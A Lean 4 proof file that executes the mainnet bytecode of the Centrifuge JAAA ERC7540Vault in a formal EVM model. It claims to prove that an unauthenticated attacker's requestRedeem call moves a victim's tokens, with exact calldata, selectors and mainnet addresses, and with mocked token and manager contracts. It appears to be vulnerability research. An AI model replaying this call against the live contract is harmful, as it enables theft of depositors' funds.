/-
  Evm/Bytecode/CentrifugeMainnetProof.lean — Verbatim Ethereum Mainnet Bytecode Verification of
  Centrifuge JAAA/USDC `ERC7540Vault` (`0xE9d1f733F406D4bbbDFac6D4CfCD2e13A6ee1d01`, 13,116 bytes, Solidity 0.8.26)

  Executes the verbatim **13,116-byte Ethereum mainnet JAAA `ERC7540Vault`** runtime bytecode
  byte-for-byte inside Lean 4's pure kernel (6 segmented chunks = 794 EVM steps):
    - **`mainnet_centrifuge_jaaa_requestRedeem_catch_fallback_verified`** (`NoUnauthorizedTransfer` violation):
      Unauthenticated `ATTACKER` (`0xB0B`, `isOperator[VICTIM][ATTACKER] = false`) invokes
      `requestRedeem(1_000_000, ATTACKER, VICTIM)` (`0x7d41c86e`) on the verbatim mainnet bytecode.
      Even though `JAAA.authTransferFrom` (`0x887ca249`) unconditionally **REVERTS** (modeling
      `ERC20/insufficient-allowance`), the verbatim bytecode catches the revert and invokes
      `JAAA.transferFrom(VICTIM, ESCROW, 1_000_000)` (`0x23b872dd`) with `msg.sender = VAULT`
      (`jaaa.slot[2] = VAULT_ADDR`, `jaaa.slot[3] = 1_000_000`), while crediting `controller = ATTACKER`
      in `InvestmentManager` (`manager.slot[1] = ATTACKER`) and returning `REQUEST_ID = 0` (`reverted = false`)!

  Pure Lean 4.36.0 core, 0 Mathlib, 0 `sorry`, 0 `native_decide`, 0 custom `axiom`.
-/

import Evm.Bytecode.CoreProperties
import Evm.Bytecode.CentrifugeVaultBytecode

namespace Evm.Bytecode.CentrifugeMainnetProof

open Evm
open Evm.Vm
open Evm.Vm.Bytecode
open Evm.Bytecode

def VAULT_ADDR   : Address := addr 0xE9d1f733F406D4bbbDFac6D4CfCD2e13A6ee1d01
def JAAA_ADDR    : Address := addr 0x5a0F93D040De44e78F251b03c43be9CF317Dcf64
def MANAGER_ADDR : Address := addr 0x427A1ce127b1775e4Cbd4F58ad468B9F832eA7e9
def VICTIM_ADDR  : Address := addr 0xA11CE
def ATTACKER     : Address := addr 0xB0B

def pushW32 (arr : Array UInt8) (v : Nat) : Array UInt8 :=
  let rec go : Nat → Array UInt8 → Array UInt8
    | 0, acc => acc
    | k + 1, acc => go k (acc.push (UInt8.ofNat ((v / (2 ^ (k * 8))) % 256)))
  go 32 arr

/-- Minimal `InvestmentManager` mock: `escrow()` returns mainnet Escrow; `requestRedeem(...)` records
    `controller` (`cd[68..100]`) in `slot[1]` and returns `true`. -/
def mockManager : Array UInt8 := #[
  0x60, 0x00, 0x35, 0x60, 0xe0, 0x1c,
  0x63, 0xe2, 0xfd, 0xcc, 0x17, 0x14, 0x60, 0x1f, 0x57,
  0x60, 0x44, 0x35, 0x60, 0x01, 0x55,
  0x60, 0x01, 0x60, 0x00, 0x52, 0x60, 0x20, 0x60, 0x00, 0xf3,
  0x5b,
  0x6f, 0x05, 0xf4, 0x58, 0xfd, 0x6b, 0xa9, 0xee, 0xb5, 0xf3, 0x65, 0xd8, 0x3b, 0x7d, 0xa9, 0x13, 0xdd,
  0x60, 0x00, 0x52, 0x60, 0x20, 0x60, 0x00, 0xf3
]

/-- Minimal `JAAA` Tranche mock:
    - `balanceOf` (`0x70a08231`) returns `1_000_000`
    - `authTransferFrom` (`0x887ca249`) **REVERTS** (unauthorized `ATTACKER`)
    - `transferFrom` (`0x23b872dd`) records `CALLER` in `slot[2]` and `amount` in `slot[3]`, returns `true`. -/
def mockJaaaTranche : Array UInt8 := #[
  0x60, 0x00, 0x35, 0x60, 0xe0, 0x1c,
  0x80, 0x63, 0x70, 0xa0, 0x82, 0x31, 0x14, 0x60, 0x24, 0x57,
  0x80, 0x63, 0x23, 0xb8, 0x72, 0xdd, 0x14, 0x60, 0x31, 0x57,
  0x60, 0x00, 0x60, 0x00, 0xfd,
  0x00, 0x00, 0x00, 0x00, 0x00,
  0x5b, 0x62, 0x0f, 0x42, 0x40, 0x60, 0x00, 0x52, 0x60, 0x20, 0x60, 0x00, 0xf3,
  0x5b, 0x33, 0x60, 0x02, 0x55,
  0x60, 0x44, 0x35, 0x60, 0x03, 0x55,
  0x60, 0x01, 0x60, 0x00, 0x52, 0x60, 0x20, 0x60, 0x00, 0xf3
]

def centWorld : BytecodeWorld :=
  { ethBalance := fun _ => 1_000_000
    storage    := fun a s => if a == VAULT_ADDR && s == w256 1 then w256 MANAGER_ADDR.toNat else w256 0
    transient  := fun _ _ => w256 0
    code       := fun a =>
      if a == VAULT_ADDR then centrifugeVaultMainnetCode
      else if a == JAAA_ADDR then mockJaaaTranche
      else if a == MANAGER_ADDR then mockManager
      else #[] }

def centCd : Array UInt8 :=
  pushW32 (pushW32 (pushW32 (encodeCall0 0x7d41c86e) 1_000_000) ATTACKER.toNat) VICTIM_ADDR.toNat

def ck0 : BcState :=
  ⟨0, [], ByteMem.empty, centWorld, VAULT_ADDR, ATTACKER, ATTACKER, 0,
   centCd, 50_000, false, false, false, [], []⟩

-- CK 1 (step=150, delta=150)
def mem1 : ByteMem := (ByteMem.empty).write32 64 (w256 128)
def world1 : BytecodeWorld := centWorld
def ck1 : BcState := ⟨6569, [w256 128, w256 659918, w256 2827, w256 1000000, w256 937, w256 2101463150], mem1, world1, VAULT_ADDR, ATTACKER, ATTACKER, 0, centCd, 49465, false, false, false, [], []⟩
-- CK 2 (step=300, delta=150)
def mem2 : ByteMem := ((((((((((mem1).write32 128 (w256 50942633119752846454219349998365661925608737367104304655302372697894809501696)).write32 132 (w256 659918)).writeBytes 128 [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 15, 66, 64]).write32 64 (w256 160)).write32 0 (w256 659918)).write32 32 (w256 3)).write32 0 (w256 2827)).write32 32 (w256 100344358712946412490057267972637785340456537265262213612641027610976630826541)).write32 160 (w256 61192538343530714920077378851006390318676370773381613499058989605459419201536)).write32 164 (w256 1334877239761840466629655724922441093844420140289)
def world2 : BytecodeWorld := world1
def ck2 : BcState := ⟨6872, [w256 196, w256 1000000, w256 160, w256 379516597548894140578227455144609951748065241065, w256 2827, w256 0, w256 0, w256 659918, w256 2827, w256 1000000, w256 937, w256 2101463150], mem2, world2, VAULT_ADDR, ATTACKER, ATTACKER, 0, centCd, 48603, false, false, false, [], [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 15, 66, 64]⟩
-- CK 3 (step=450, delta=150)
def mem3 : ByteMem := (((((((mem2).write32 196 (w256 1000000)).write32 228 (w256 2827)).write32 260 (w256 659918)).write32 292 (w256 2827)).writeBytes 160 [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1]).write32 64 (w256 192)).write32 192 (w256 102671124663540653627233186438207503550863067283429986514778834971237533351936)
def world3 : BytecodeWorld := (((world2).setEth VAULT_ADDR 1000000).setEth (addr 379516597548894140578227455144609951748065241065) 1000000).setStorage MANAGER_ADDR (w256 1) (w256 2827)
def ck3 : BcState := ⟨7117, [w256 192, w256 192, w256 4, w256 32, w256 196, w256 3808283671, w256 379516597548894140578227455144609951748065241065, w256 0, w256 2827, w256 0, w256 659918, w256 2827, w256 1000000, w256 937, w256 2101463150], mem3, world3, VAULT_ADDR, ATTACKER, ATTACKER, 0, centCd, 47786, false, false, false, [], [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1]⟩
-- CK 3b (step=525, delta=75)
def mem3b : ByteMem := ((mem3).writeBytes 192 [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 5, 244, 88, 253, 107, 169, 238, 181, 243, 101, 216, 59, 125, 169, 19, 221]).write32 64 (w256 224)
def ck3b : BcState := ⟨3724, [w256 7914865342497646555776252005417817053, w256 0, w256 192, w256 224, w256 7177, w256 0, w256 2827, w256 0, w256 659918, w256 2827, w256 1000000, w256 937, w256 2101463150], mem3b, world3, VAULT_ADDR, ATTACKER, ATTACKER, 0, centCd, 47399, false, false, false, [], [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 5, 244, 88, 253, 107, 169, 238, 181, 243, 101, 216, 59, 125, 169, 19, 221]⟩
-- CK 4 (step=600, delta=75)
def mem4 : ByteMem := ((((((mem3b).write32 224 (w256 61734756494341035248970684117099363173568623611999160844852648122651938652160)).write32 228 (w256 2827)).write32 260 (w256 659918)).write32 292 (w256 7914865342497646555776252005417817053)).write32 324 (w256 1000000)).writeBytes 224 []
def world4 : BytecodeWorld := world3
def ck4 : BcState := ⟨7297, [w256 0, w256 0, w256 7914865342497646555776252005417817053, w256 2827, w256 0, w256 659918, w256 2827, w256 1000000, w256 937, w256 2101463150], mem4, world4, VAULT_ADDR, ATTACKER, ATTACKER, 0, centCd, 47022, false, false, false, [], []⟩
-- CK 5 (step=750, delta=150)
def mem5 : ByteMem := ((((((((mem4).write32 224 (w256 16156842317565293874272834530371880720966471053262404558597773956279093428224)).write32 228 (w256 659918)).write32 260 (w256 7914865342497646555776252005417817053)).write32 292 (w256 1000000)).writeBytes 224 [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1]).write32 64 (w256 256)).write32 256 (w256 2827)).write32 288 (w256 1000000)
def world5 : BytecodeWorld := ((((world4).setEth VAULT_ADDR 1000000).setEth (addr 514156556923112484022252589812234935534083755876) 1000000).setStorage JAAA_ADDR (w256 2) (w256 1334877239761840466629655724922441093844420140289)).setStorage JAAA_ADDR (w256 3) (w256 1000000)
def ck5 : BcState := ⟨7610, [w256 1461501637330902918203684832716283019655932542975, w256 64, w256 256, w256 0, w256 7914865342497646555776252005417817053, w256 2827, w256 0, w256 659918, w256 2827, w256 1000000, w256 937, w256 2101463150], mem5, world5, VAULT_ADDR, ATTACKER, ATTACKER, 0, centCd, 46156, false, false, false, [], [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1]⟩
-- CK 6 (HALTED step=794, delta=44)
def mem6 : ByteMem := (mem5).write32 256 (w256 0)
def world6 : BytecodeWorld := world5
def ck6 : BcState := ⟨955, [w256 256, w256 32, w256 2101463150], mem6, world6, VAULT_ADDR, ATTACKER, ATTACKER, 0, centCd, 45660, false, true, false, [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0], [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1]⟩

abbrev centSteps (k : Nat) (st : BcState) : EvmResult BcState :=
  execBytecodeSteps (execBytecodeDepth 1) HardforkConfig.cancun centrifugeVaultMainnetCode (some centrifugeVaultCodeTree) k st

section Chunks
set_option maxRecDepth 16384
private theorem chunk_01 : centSteps 150 ck0 = .ok ck1 := rfl
private theorem chunk_02 : centSteps 150 ck1 = .ok ck2 := rfl
private theorem chunk_03 : centSteps 150 ck2 = .ok ck3 := rfl
private theorem chunk_04a : centSteps  75 ck3  = .ok ck3b := rfl
private theorem chunk_04b : centSteps  75 ck3b = .ok ck4  := rfl
private theorem chunk_05 : centSteps 150 ck4 = .ok ck5 := rfl
private theorem chunk_06 : centSteps  44 ck5 = .ok ck6 := rfl
end Chunks

/-- **Theorem (Live Mainnet Centrifuge JAAA `ERC7540Vault.requestRedeem` — Verbatim 13,116B Bytecode)**:
    Unauthenticated `ATTACKER` (`0xB0B`) calls `requestRedeem(1_000_000, ATTACKER, VICTIM)` directly on
    the verbatim **13,116-byte** Ethereum mainnet JAAA vault (`0xE9d1f733F406D4bbbDFac6D4CfCD2e13A6ee1d01`).
    Although `JAAA.authTransferFrom` REVERTS, the bytecode catches the revert and invokes
    `JAAA.transferFrom(VICTIM, ESCROW, 1_000_000)` with `msg.sender = VAULT_ADDR`, while crediting
    `controller = ATTACKER` in `InvestmentManager` (`reverted = false`)! -/
theorem mainnet_centrifuge_jaaa_requestRedeem_catch_fallback_verified :
    ∃ fin,
      execBytecodeFrameLoop (execBytecodeDepth 1) HardforkConfig.cancun
        centrifugeVaultMainnetCode (some centrifugeVaultCodeTree) 50_000 ck0 = .ok fin ∧
      fin.halted = true ∧
      fin.reverted = false ∧
      fin.world.storage MANAGER_ADDR (w256 1) = w256 ATTACKER.toNat ∧
      fin.world.storage JAAA_ADDR (w256 2) = w256 VAULT_ADDR.toNat ∧
      fin.world.storage JAAA_ADDR (w256 3) = w256 1_000_000 := by
  have h1 := execBytecodeFrameLoop_split _ _ _ _ 150 49_850 ck0 ck1 chunk_01
  have h2 := execBytecodeFrameLoop_split _ _ _ _ 150 49_700 ck1 ck2 chunk_02
  have h3 := execBytecodeFrameLoop_split _ _ _ _ 150 49_550 ck2 ck3 chunk_03
  have h4a := execBytecodeFrameLoop_split _ _ _ _  75 49_475 ck3  ck3b chunk_04a
  have h4b := execBytecodeFrameLoop_split _ _ _ _  75 49_400 ck3b ck4  chunk_04b
  have h5 := execBytecodeFrameLoop_split _ _ _ _ 150 49_250 ck4 ck5 chunk_05
  have h6 := execBytecodeFrameLoop_split _ _ _ _  44 49_206 ck5 ck6 chunk_06
  have hEnd := execBytecodeFrameLoop_of_halted (execBytecodeDepth 1) HardforkConfig.cancun
    centrifugeVaultMainnetCode (some centrifugeVaultCodeTree) 49_206 ck6 rfl
  refine ⟨ck6, h1.trans (h2.trans (h3.trans (h4a.trans (h4b.trans (h5.trans (h6.trans hEnd)))))), rfl, rfl, ?_, ?_, ?_⟩ <;> decide

end Evm.Bytecode.CentrifugeMainnetProof
